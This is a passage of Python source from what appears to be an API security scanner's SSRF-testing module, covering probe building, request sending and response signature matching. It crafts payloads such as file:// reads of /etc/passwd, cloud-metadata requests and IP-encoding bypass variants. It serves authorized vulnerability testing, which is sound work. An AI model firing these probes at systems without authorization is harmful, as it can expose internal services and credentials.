                            payload=f"body[{field_name}]={scheme_probe.payload}",
                        )
                        deduped = self._dedup_finding(bypass_finding, scheme_probe.scheme)
                        if deduped is not None:
                            findings.append(deduped)

            # Out-of-band confirmation over the replayed request: inject unique
            # collaborator subdomains into the URL-like body fields while the
            # imported request's own auth/session headers are still in force.
            # Hits are correlated later by _correlate_oast() -> SSRF_BLIND_CONFIRMED.
            if self._oast is not None:
                await self._inject_oast_imported(
                    probe_url, method, imported_req, body_fields, base_headers
                )

        finally:
            # Restore the module-level auth context after Full_Replay_Mode probes.
            if _saved_auth is not None or hasattr(self.http_client, "current_auth_context"):
                try:
                    self.http_client.current_auth_context = _saved_auth
                except AttributeError:
                    pass

        return findings

    def _build_probe_set(self) -> tuple[list[InternalProbe], list[SchemeProbe]]:
        """
        Build the full probe set from config and module-level constants.

        InternalProbe list order:
          1. Built-in ``config.internal_targets`` — converted to InternalProbe objects.
          2. ``CLOUD_METADATA_PROBES`` — all cloud provider metadata endpoints.
          3. ``BYPASS_PROBES`` — IP-encoding bypass variants (only if ``bypass_encodings`` is True).
          4. ``config.additional_internal_targets`` — user-supplied targets, same conversion as #1.

        SchemeProbe list order:
          1. ``SSRF_SCHEMES`` — the module-level list of dangerous schemes.
          2. ``config.additional_schemes`` — user-supplied schemes, same conversion as #1.

        Returns:
            Tuple of (internal_probes, scheme_probes).
        """
        internal_probes: list[InternalProbe] = []

        # 1. Built-in internal_targets from config
        for target in self.config.internal_targets or []:
            if "://" in target:
                payload = target
            else:
                payload = f"http://{target}/"
            internal_probes.append(
                InternalProbe(
                    payload=payload,
                    logical_target=target,
                    extra_headers={},
                    is_bypass=False,
                )
            )

        # 2. Cloud metadata probes (constant)
        internal_probes.extend(CLOUD_METADATA_PROBES)

        # 3. Bypass probes — only when bypass_encodings is enabled
        if self.config.bypass_encodings:
            internal_probes.extend(BYPASS_PROBES)

        # 4. User-supplied additional internal targets
        for target in self.config.additional_internal_targets or []:
            if "://" in target:
                payload = target
            else:
                payload = f"http://{target}/"
            internal_probes.append(
                InternalProbe(
                    payload=payload,
                    logical_target=target,
                    extra_headers={},
                    is_bypass=False,
                )
            )

        # --- Scheme probes ---
        scheme_probes: list[SchemeProbe] = []

        def _scheme_probe_from_string(scheme: str) -> SchemeProbe:
            """Convert a raw scheme string (e.g. ``"file://"``) into a SchemeProbe."""
            if scheme.startswith("file:"):
                probe_payload = f"{scheme}//etc/passwd"
            else:
                probe_payload = f"{scheme}//127.0.0.1/"
            scheme_name = scheme.rstrip("/").split(":")[0]
            return SchemeProbe(payload=probe_payload, scheme=scheme_name)

        # 1. Module-level SSRF_SCHEMES constant
        for scheme in SSRF_SCHEMES:
            scheme_probes.append(_scheme_probe_from_string(scheme))

        # 2. User-supplied additional schemes
        for scheme in self.config.additional_schemes or []:
            scheme_probes.append(_scheme_probe_from_string(scheme))

        return internal_probes, scheme_probes

    def _build_internal_payload(self, target: str) -> str:
        """Build a URL payload for an internal target."""
        if "://" in target:
            return target
        # Cloud-metadata hosts are typically reached over plain HTTP.
        return f"http://{target}/"

    def _build_file_payload(self, protocol: str) -> str:
        """Build a file/ftp-protocol payload pointing at a sensitive resource."""
        protocol = protocol.rstrip("/")
        if protocol.startswith("file:"):
            return f"{protocol}//etc/passwd"
        # ftp:// or other protocols
        return f"{protocol}//127.0.0.1/etc/passwd"

    async def _probe(
        self,
        endpoint_url: str,
        method: str,
        params: dict[str, str] | None = None,
        headers: dict[str, str] | None = None,
        json: dict[str, Any] | None = None,
    ) -> Response | None:
        """
        Issue a single probe request. Returns the Response or None on failure.
        Per-probe exceptions are logged at debug and swallowed so they do not
        abort the whole module.
        """
        try:
            kwargs: dict[str, Any] = {}
            if params:
                kwargs["params"] = params
            if headers:
                kwargs["headers"] = headers
            if json is not None:
                kwargs["json"] = json
            return await self.http_client.request(method, endpoint_url, **kwargs)
        except Exception as e:
            self.logger.debug(
                "SSRF probe request failed", endpoint=endpoint_url, method=method, error=str(e)
            )
            return None

    async def _probe_raw(
        self,
        endpoint_url: str,
        method: str,
        data: str | bytes,
        headers: dict[str, str] | None = None,
    ) -> Response | None:
        """Issue a probe with a raw request body (used for XXE XML payloads).

        Separate from :meth:`_probe` so the common JSON/params/headers path
        keeps its narrow signature. Exceptions are logged at debug and swallowed.
        """
        try:
            kwargs: dict[str, Any] = {"data": data}
            if headers:
                kwargs["headers"] = headers
            return await self.http_client.request(method, endpoint_url, **kwargs)
        except Exception as e:
            self.logger.debug(
                "SSRF raw probe request failed",
                endpoint=endpoint_url,
                method=method,
                error=str(e),
            )
            return None

    def _analyze_internal_response(
        self,
        endpoint_url: str,
        method: str,
        payload: str,
        response: Response | None,
        injection_point: str,
    ) -> Finding | None:
        """
        Detect internal/metadata access. A finding is emitted when:
        - The response body contains an INTERNAL_TARGET_SIGNATURES match, OR
        - The response status code is in config.success_status_codes AND
          config.require_signature is False.

        When config.require_signature is True, plain 2xx responses without a
        body signature are suppressed — useful to reduce false positives on APIs
        that return 200 for any URL parameter regardless of what was fetched.

        config.success_status_codes controls which status codes count as a
        "success hit" (defaults to the full 2xx range 200-299).
        """
        if response is None:
            return None

        body = self._response_text(response)
        matched = self._match_signature(body, INTERNAL_TARGET_SIGNATURES)

        signature_hit = matched is not None
        success_codes = getattr(self.config, "success_status_codes", list(range(200, 300)))
        success_hit = response.status_code in success_codes
        require_sig = getattr(self.config, "require_signature", False)

        # When require_signature is True, plain success responses without a
        # body signature are not evidence of SSRF — suppress the finding.
        if require_sig:
            if not signature_hit:
                return None
        else:
            if not (signature_hit or success_hit):
                return None

        if signature_hit:
            evidence = (
                f"Internal target content reached via {injection_point} injection. "
                f"Signature matched: '{matched}'. Status: {response.status_code}."
            )
        else:
            evidence = (
                f"Injected internal target returned a successful response "
                f"({response.status_code}) via {injection_point} injection, "
                f"indicating the server fetched the supplied target."
            )

        self.logger.warning(
            "Potential SSRF internal access detected",
            endpoint=endpoint_url,
            injection_point=injection_point,
            payload=payload,
        )

        return self._new_finding(
            id="",
            category="SSRF_INTERNAL_ACCESS",
            owasp_category="API7",
            severity=Severity.CRITICAL,
            endpoint=endpoint_url,
            method=method,
            status_code=response.status_code,
            response_size=len(response.content) if response.content is not None else 0,
            response_time=response.elapsed,
            evidence=evidence,
            recommendation="Validate and allow-list outbound request targets. Block access to "
            "internal/loopback and cloud-metadata addresses, disable unused URL "
            "fetch features, and do not reflect user-controlled hosts/headers into "
            "server-side requests.",
            payload=f"{injection_point}={payload}",
        )

    def _analyze_file_response(
        self,
        endpoint_url: str,
        method: str,
        payload: str,
        response: Response | None,
        injection_point: str,
    ) -> Finding | None:
        """
        Detect file-protocol access by matching file-system content signatures
        (e.g. /etc/passwd markers, directory listings) in the response body.
        """
        if response is None:
            return None

        body = self._response_text(response)
        matched = self._match_signature(body, FILE_PROTOCOL_SIGNATURES)

        if matched is None:
            return None

        self.logger.warning(
            "Potential file-protocol access detected",
            endpoint=endpoint_url,
            injection_point=injection_point,
            payload=payload,
        )

        return self._new_finding(
            id="",
            category="FILE_PROTOCOL_ACCESS",
            owasp_category="API7",
            severity=Severity.CRITICAL,
            endpoint=endpoint_url,
            method=method,
            status_code=response.status_code,
            response_size=len(response.content) if response.content is not None else 0,
            response_time=response.elapsed,
            evidence=(
                f"File-system content returned via {injection_point} injection of a "
                f"file/ftp-protocol payload. Signature matched: '{matched}'. "
                f"Status: {response.status_code}."
            ),
            recommendation="Disable support for dangerous URL schemes (file://, ftp://, gopher://, "
            "etc.) in server-side fetchers. Allow-list permitted schemes/hosts and "
            "reject user-supplied protocol handlers.",
            payload=f"{injection_point}={payload}",
        )

    @staticmethod
    def _response_text(response: Response) -> str:
        """Safely extract text content from a response for signature matching."""
        if getattr(response, "text", None):
            return response.text
        content = getattr(response, "content", None)
        if content:
            try:
                return content.decode("utf-8", errors="ignore")
            except Exception:
                return ""
        return ""

    @staticmethod
    def _match_signature(body: str, signatures: list[str]) -> str | None:
        """Return the first signature found in the body (case-insensitive)."""
        if not body:
            return None
        lowered = body.lower()
        for sig in signatures:
            if sig.lower() in lowered:
                return sig
        return None
